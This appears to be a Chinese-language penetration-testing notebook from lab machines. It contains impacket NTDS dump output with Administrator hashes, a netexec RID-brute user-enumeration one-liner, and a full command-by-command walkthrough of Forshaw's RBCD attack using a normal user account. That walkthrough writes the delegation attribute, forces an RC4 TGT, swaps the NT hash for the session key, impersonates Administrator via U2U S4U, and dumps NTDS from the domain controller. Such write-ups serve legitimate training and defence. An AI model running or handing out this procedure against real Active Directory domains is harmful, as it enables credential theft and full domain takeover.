Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0b133be956bfaddf9cea56701affddec:::
[*] Kerberos keys grabbed
Administrator:0x14:977d41fb9cb35c5a28280a6458db3348ed1a14d09248918d182a9d3866809d7b
Administrator:0x13:5ebe190ad8b5efaaae5928226046dfc0
Administrator:aes256-cts-hmac-sha1-96:1acd569d364cbf11302bfe05a42c4fa5a7794bab212d0cda92afb586193eaeb2
Administrator:aes128-cts-hmac-sha1-96:7b6b4158f2b9356c021c2b35d000d55f
Administrator:0x17:0b133be956bfaddf9cea56701affddec
[*] Cleaning up...
```

## 小bash脚本抽取用户

```bash
netexec smb dc.sendai.vl -u '' -p '' --rid-brute | grep SidTypeUser | cut -d'\' -f2 | cut -d' ' -f1 > users.txt
```

## RBCD 利用笔记：`AddAllowedToAct` 权限（普通用户对 DC 的 RBCD 案例）

> 场景：`phantom.vl` 域中，普通用户对 `DC$` 拥有 `AddAllowedToAct`（即 `msDS-AllowedToActOnBehalfOfOtherIdentity` 写权限），域机器账户配额（MAQ）被设为 0，无法创建机器账户。最终通过 **Forshaw 无 SPN RBCD 技巧** 拿到 `Administrator` 的票据并 dump NTDS。

---

### 一、权限含义

**`AddAllowedToAct`** 本质是：对目标**计算机对象**的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 属性拥有写权限。

- 这个属性正是 **RBCD（资源型约束委派）** 的配置项。
- 写入格式：一个安全描述符（Security Descriptor），其中 ACE 包含“被允许代表其他用户认证的服务账户”的 SID。
- 效果：被写入的账户（如 `wsilva` / `crose`）可以对该计算机（如 `DC$`）执行 **S4U2Proxy**，冒充任意域用户（含 Administrator）。

text

```subunit
DC$ 的 msDS-AllowedToActOnBehalfOfOtherIdentity
  └─ ACE: wsilva (S-1-5-21-...-1114)  →  允许 wsilva 代表他人访问 DC$
```

---

### 二、目标环境特点（Phantom）

| 项目 | 值 | 影响 |
| --- | --- | --- |
| 域控 | `DC.phantom.vl` / `10.129.234.63` | 目标 |
| 域功能级别 | Windows Server 2022 | 支持 RBCD |
| **MachineAccountQuota** | **0** | **无法创建机器账户，只能拿普通用户做 RBCD** |
| 控制账户 | `wsilva` / `crose`（普通用户，无 SPN） | 需要绕过 S4U2Self 的 SPN 限制 |
| 攻击权限 | 对 `DC$` 有 `AddAllowedToAct` | 可写 RBCD 属性 |
| RC4 | 域内仍启用 | 技巧前提 |

> **关键难点**：标准 RBCD 要求委派账户有 SPN（通常是机器账户）。MAQ=0 且只有普通用户时，必须使用 **U2U + 修改 NT Hash 为 TGT 会话密钥** 的绕过方法（James Forshaw, *Exploiting RBCD Using a Normal User Account*）。

---

### 三、攻击原理（Forshaw 技巧）

普通用户直接跑 S4U 会失败：

| 阶段 | 报错 | 原因 |
| --- | --- | --- |
| S4U2Self | `KDC_ERR_S_PRINCIPAL_UNKNOWN` | KDC 不知道用哪个密钥加密票据（用户无 SPN） |
| S4U2Proxy | `KDC_ERR_BADOPTION` | KDC 无法解密 S4U2Self 返回的票据 |

**绕过思路：**

1. 用 **U2U（User-to-User）** 扩展请求 S4U2Self，让票据用 **TGT 会话密钥**加密。
2. 在 S4U2Self 与 S4U2Proxy 之间，把该用户的 **NT Hash 改成 TGT 会话密钥**。
3. 这样 KDC 在 S4U2Proxy 阶段用“用户长期密钥”解密票据时，正好等于会话密钥 → 解密成功 → 签发票据。

**前提条件：**

- TGT 必须是 **RC4（`rc4_hmac`）**，因为只有 RC4 会话密钥是 16 字节、可直接当作 NT Hash 写入。
- TGT 必须带 `forwardable` 标志。
- 目标账户（Administrator）不能是 `NOT_DELEGATED` 或 Protected Users。
- 被牺牲的用户账户密码会被改掉（sacrificial account）。

---

### 四、实操流程（以 `wsilva` 为例）

#### Step 0：确认权限与属性

```pgsql
# 查看 DC$ 当前 RBCD 属性
bloodyAD -d phantom.vl -u <user> -p '<pass>' -H 10.129.234.63 \
  get object 'DC$' --attr msDS-AllowedToActOnBehalfOfOtherIdentity
```

#### Step 1：写入 RBCD（授予 wsilva 委派权）

```oxygene
impacket-rbcd -delegate-to 'DC$' -delegate-from wsilva -action write \
  phantom/wsilva:0xdf0xdf -dc-ip 10.129.234.63
```

输出确认：

```scss
[*] Delegation rights modified successfully!
[*] wsilva can now impersonate users on DC$ via S4U2Proxy
[*]     wsilva  (S-1-5-21-...-1114)
```

#### Step 2：获取 TGT（必须 RC4）

```apache
impacket-getTGT phantom.vl/wsilva:0xdf0xdf -dc-ip 10.129.234.63
```

如默认拿到 AES256，需强制 RC4（`krb5.conf` 设置 `default_tkt_enctypes = rc4-hmac`，或设置账户 `msDS-SupportedEncryptionTypes=4`）。

#### Step 3：提取 TGT 会话密钥

```
impacket-describeTicket wsilva.ccache
```

关键输出：

text

```nix
[*] Ticket Session Key : 8cc899da87639dd564a43f75d8d74b1a   # 32 hex = 16 字节
[*] KeyType           : rc4_hmac
[*] Flags             : forwardable, ...                      # 必须 forwardable
```

#### Step 4：把用户 NT Hash 改成会话密钥

```apache
impacket-changepasswd -newhashes :8cc899da87639dd564a43f75d8d74b1a \
  phantom/wsilva:0xdf0xdf@dc.phantom.vl -p smb-samr
```

> ⚠️ 此步之后 **wsilva 原密码失效**，属于牺牲账户。

#### Step 5：U2U 请求 Administrator 的 CIFS 票据

bash

```stylus
KRB5CCNAME=wsilva.ccache impacket-getST -u2u -impersonate Administrator \
  -spn cifs/DC.phantom.vl phantom.vl/wsilva -k -no-pass -dc-ip 10.129.234.63
```

成功输出：

```angelscript
[*] Requesting S4U2self+U2U
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_DC.phantom.vl@PHANTOM.VL.ccache
```

> **重要**：`KRB5CCNAME` 必须指向 **Step 2 的原始 TGT**，不能用改密后重新获取的新 TGT，否则会话密钥不匹配，会再次 `KDC_ERR_BADOPTION`。

### Step 6：用票据 dump NTDS

```stylus
KRB5CCNAME=Administrator@cifs_DC.phantom.vl@PHANTOM.VL.ccache \
  netexec smb dc.phantom.vl --use-kcache --ntds --user Administrator
```

成功输出：

```css
SMB  [+] phantom.vl\Administrator from ccache (Pwn3d!)
SMB  [+] Dumping the NTDS ...
SMB  Administrator:500:aad3b435b51404eeaad3b435b51404ee:aa2abd9db4f5984e657f834484512117:::
```

---

### 五、关键检查清单

| 检查项 | 命令 / 方法 | 期望 |
| --- | --- | --- |
| RBCD 属性已写入 | `bloodyAD get object 'DC$' --attr msDS-AllowedToActOnBehalfOfOtherIdentity` | 含目标用户 SID |
| TGT 为 RC4 | `describeTicket` → `KeyType` | `rc4_hmac` |
| TGT 可转发 | `describeTicket` → `Flags` | 含 `forwardable` |
| Administrator 可委派 | `get object Administrator --attr userAccountControl,memberOf` | 无 `0x100000`，不在 Protected Users |
| 会话密钥长度 | `describeTicket` | 32 hex（16 字节） |
| getST 用的 ccache | `KRB5CCNAME` | **改密前的原始 TGT** |

---

### 六、常见报错与处理

| 报错 | 原因 | 处理 |
| --- | --- | --- |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN`（S4U2Self） | 用户无 SPN | 改用 **U2U**（`-u2u`） |
| `KDC_ERR_BADOPTION`（S4U2Proxy） | KDC 无法解密票据 / 会话密钥不匹配 | 确保 NT Hash = 原始 TGT 会话密钥；`KRB5CCNAME` 指向原始 TGT |
| `Wrong key length`（getTGT `-hashes`） | 提供了 AES256（32 字节）密钥 | 强制 RC4，拿 16 字节会话密钥 |
| `invalidCredentials`（bloodyAD） | 用户密码已被上一步改掉 | 用有 `ForceChangePassword` 权限的账户重置密码 |
| `kinit: invalid option -- 'e'` | MIT kinit 不支持 `-e` | 用 `krb5.conf` 强制 `rc4-hmac` |

---

### 七、要点总结

1. **`AddAllowedToAct` = 可写 RBCD 属性**，是 RBCD 攻击的入口权限。
2. **MAQ=0 时**，不要想着建机器账户，直接拿普通用户做 RBCD。
3. 普通用户无 SPN → **必须走 U2U + 改 NT Hash 为 TGT 会话密钥** 的 Forshaw 技巧。
4. **RC4 是硬前提**，AES 会话密钥无法直接当 NT Hash 用。
5. **getST 必须用改密前的原始 TGT**，这是最容易踩的坑。
6. 牺牲账户密码会失效，事后需用有权限的账户重置恢复。
7. 拿到 `cifs/DC` 票据后即可 `secretsdump` / `--ntds` 拿域管哈希，完成域控接管。
